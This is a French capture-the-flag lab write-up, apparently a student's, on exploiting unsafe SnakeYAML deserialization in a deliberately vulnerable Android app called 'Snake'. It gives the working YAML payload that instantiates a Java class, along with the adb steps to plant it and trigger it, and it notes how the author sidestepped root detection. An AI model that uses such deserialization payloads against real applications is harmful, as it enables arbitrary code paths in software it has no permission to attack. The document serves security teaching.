# LAB19-Security — Exploitation SnakeYAML dans l’application Snake

## Objectif du TP

Le but de ce challenge est :

* analyser une application Android vulnérable,
* identifier une désérialisation SnakeYAML,
* exploiter cette vulnérabilité via un fichier YAML externe,
* déclencher l’exécution d’une classe Java (`BigBoss`),
* récupérer le flag dans les logs Android (`logcat`).

---

# 1. Installation de l’application

Installation de l’APK sur l’émulateur Android :

```bash
adb install -r snake.apk
```
<img width="957" height="76" alt="image" src="https://github.com/user-attachments/assets/69b7e5d8-795d-4258-b84e-b5ade7d56a60" />

L’application s’installe correctement mais ne montre rien d’intéressant au lancement.
<img width="746" height="714" alt="Screenshot 2026-05-23 161946" src="https://github.com/user-attachments/assets/658931c4-14eb-433a-8bb4-f15ccdf4a8c2" />
<img width="856" height="856" alt="Screenshot 2026-05-23 154003" src="https://github.com/user-attachments/assets/87ec5ca7-7b89-4c58-88e4-333c99601ca4" />


---

# 2. Analyse du AndroidManifest.xml

Après décompilation avec `apktool`, on observe dans le manifest :
<img width="1919" height="202" alt="image" src="https://github.com/user-attachments/assets/b936cc1b-b550-4ea4-b03d-d315496e77b9" />

```xml
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
```

Cela indique que l’application lit probablement un fichier externe situé dans le stockage du téléphone.

---

# 3. Décompilation de l’APK

Décompilation avec apktool :

```bash
apktool d snake.apk -o snake_smali
```
<img width="958" height="263" alt="image" src="https://github.com/user-attachments/assets/fd199c3f-5d5e-41cc-884f-e315975776ce" />

Ouverture du code Java avec JADX :

```bash
jadx-gui snake.apk
```
<img width="1919" height="962" alt="Screenshot 2026-05-23 154838" src="https://github.com/user-attachments/assets/00a312c8-55fd-457a-9f96-d39e3131755c" />

---

# 4. Analyse de MainActivity

Dans `MainActivity`, plusieurs mécanismes de protection sont visibles :

* détection du root,
* détection de Frida,
* vérification des permissions,
* lecture d’un fichier YAML externe.

On identifie la logique suivante :

```java
if(intent.hasExtra("SNAKE")) {
    if(extra.equals("BigBoss")) {
        // lecture du fichier YAML
    }
}
```

L’application cherche alors :

```text
/storage/emulated/0/snake/Skull_Face.yml
```

---

# 5. Analyse de la classe BigBoss

Dans JADX, la classe `BigBoss` contient :

```java
public BigBoss(String str) {
    String stringFromJNI = stringFromJNI(str);

    if (str.equals("Snaaaaaaaaaaaaaake")) {
        Log.d("BigBoss: ", hexToAscii(stringFromJNI));
    }
}
```

La classe :

* charge une librairie native,
* appelle une fonction JNI,
* convertit une valeur hexadécimale en ASCII,
* affiche le résultat dans les logs.

---

# 6. Vulnérabilité SnakeYAML

Le fichier YAML est chargé avec SnakeYAML.

SnakeYAML peut instancier directement des objets Java avec la syntaxe :

```yaml
!!nom.de.classe.Java
```

Cela permet une désérialisation dangereuse.

---

# 7. Première erreur rencontrée

Le payload initial utilisé était :

```yaml
!!com.pwnsec.snake.yml.BigBoss ["Snaaaaaaaaaaaaaake"]
```

Après exécution :

```bash
adb logcat -d | findstr PWNSEC
```

on obtient :

```text
Class not found: com.pwnsec.snake.yml.BigBoss
```
<img width="1088" height="497" alt="Screenshot 2026-05-23 181740" src="https://github.com/user-attachments/assets/93de4183-76bc-4786-a171-4f54bce27074" />

Erreur identifiée :

* le package `.yml` n’existe pas.

---

# 8. Correction du payload YAML

Payload corrigé :

```yaml
!!com.pwnsec.snake.BigBoss ["Snaaaaaaaaaaaaaake"]
```
<img width="1422" height="375" alt="Screenshot 2026-05-23 160018" src="https://github.com/user-attachments/assets/38bb9827-d325-4a2a-96b7-c22d5e34dccf" />



---

# 9. Création du dossier sur le stockage externe

Création du dossier attendu :

```bash
adb shell mkdir -p /storage/emulated/0/snake
```
<img width="1103" height="63" alt="Screenshot 2026-05-23 155854" src="https://github.com/user-attachments/assets/6ae3535c-23c1-412e-8f56-99973b1dd23b" />

Envoi du fichier :

```bash
adb push Skull_Face.yml /storage/emulated/0/snake/Skull_Face.yml
```
<img width="1100" height="65" alt="Screenshot 2026-05-23 160042" src="https://github.com/user-attachments/assets/cb915840-3a8e-4eba-8728-53e01f9671e8" />

Vérification :

```bash
adb shell ls /storage/emulated/0/snake/
```
<img width="1021" height="106" alt="Screenshot 2026-05-23 181541" src="https://github.com/user-attachments/assets/5a015bae-f36b-467d-9a6e-fa6048df402f" />

Résultat :

```text
Skull_Face.yml
```

---

# 10. Vérification du contenu YAML

Commande :

```bash
adb shell cat /storage/emulated/0/snake/Skull_Face.yml
```
<img width="1021" height="106" alt="Screenshot 2026-05-23 181541" src="https://github.com/user-attachments/assets/7bf3b21c-6d14-493b-a1f2-df3cdef33f6e" />

Résultat :

```yaml
!!com.pwnsec.snake.BigBoss ["Snaaaaaaaaaaaaaake"]
```

---

# 11. Permissions Android

Vérification des permissions :

```bash
adb shell dumpsys package com.pwnsec.snake | findstr READ_EXTERNAL_STORAGE
```
<img width="1098" height="78" alt="Screenshot 2026-05-23 181601" src="https://github.com/user-attachments/assets/bdfe4ab4-e7f2-46da-b255-b710576c7b7d" />

Résultat :

```text
android.permission.READ_EXTERNAL_STORAGE: granted=true
```

La permission de lecture est correctement accordée.

---

# 12. Déclenchement de la vulnérabilité

Lancement manuel de l’activité :

```bash
adb shell am start -n com.pwnsec.snake/.MainActivity -e SNAKE BigBoss
```
<img width="1086" height="76" alt="Screenshot 2026-05-23 180859" src="https://github.com/user-attachments/assets/2f9f4f03-2ede-49d2-8106-f385fb2ed484" />

---

# 13. Lecture des logs Android

Lecture des logs :

```bash
adb logcat -d | findstr /i "PWNSEC BigBoss Skull"
```
<img width="1088" height="497" alt="Screenshot 2026-05-23 181740" src="https://github.com/user-attachments/assets/74b56b56-2264-4bf7-b0a4-29db6135cc79" />

---

# 14. Erreurs rencontrées pendant le TP

## a) Émulateur rooté

Au début, l’application crashait immédiatement.

Cause :

```bash
adb shell which su
```
<img width="679" height="66" alt="Screenshot 2026-05-23 180410" src="https://github.com/user-attachments/assets/ff54692a-a438-4418-a51f-4c6061cefb1b" />

Résultat :

```text
/system/xbin/su
```

L’application détectait le root.

Solution utilisée :

```bash
adb unroot
```

Puis création d’un nouvel émulateur Android 9.

---

## b) Mauvaise architecture CPU

Un émulateur ARM64 a ensuite été créé.

Erreur obtenue :

```text
arm64 is not supported by the emulator on x86_64 host
```
<img width="1285" height="889" alt="Screenshot 2026-05-23 182845" src="https://github.com/user-attachments/assets/a0735091-45dc-48d1-97a8-715e845805a9" />

Cause :

* incompatibilité entre ARM64 et l’émulateur x86_64 du PC.

---

## c) Mauvais payload YAML

Erreur observée :

```text
Class not found: com.pwnsec.snake.yml.BigBoss
```

Cause :

* mauvaise classe Java dans le YAML.

Correction :

```yaml
!!com.pwnsec.snake.BigBoss ["Snaaaaaaaaaaaaaake"]
```

---

# 15. Résultat attendu si l’exploitation fonctionne

Si tout fonctionne correctement :

```bash
adb logcat -d | findstr PWNSEC
```

doit afficher le flag extrait depuis la librairie JNI.

Exemple attendu :

```text
PWNSEC{xxxxxxxxxxxxxxxx}
```

ou :

```text
BigBoss: PWNSEC{xxxxxxxxxxxxxxxx}
```

Le flag est affiché dans `logcat` et non dans l’interface graphique de l’application.
<img width="730" height="76" alt="image" src="https://github.com/user-attachments/assets/7a3335d9-df9b-4bbb-a5c9-a69f2210cf23" />


---

# Conclusion

Ce TP montre :

* l’analyse statique d’une APK Android,
* l’utilisation de JADX et apktool,
* l’exploitation d’une désérialisation SnakeYAML,
* la lecture des logs Android,
* l’importance des permissions Android,
* les protections anti-root et anti-émulation.

La vulnérabilité principale provient de :

* l’utilisation non sécurisée de SnakeYAML,
* l’instanciation arbitraire de classes Java via YAML.

# Auteur :
ASSEKNOUR Sana - ENSA Marrakech / Cybersecurity
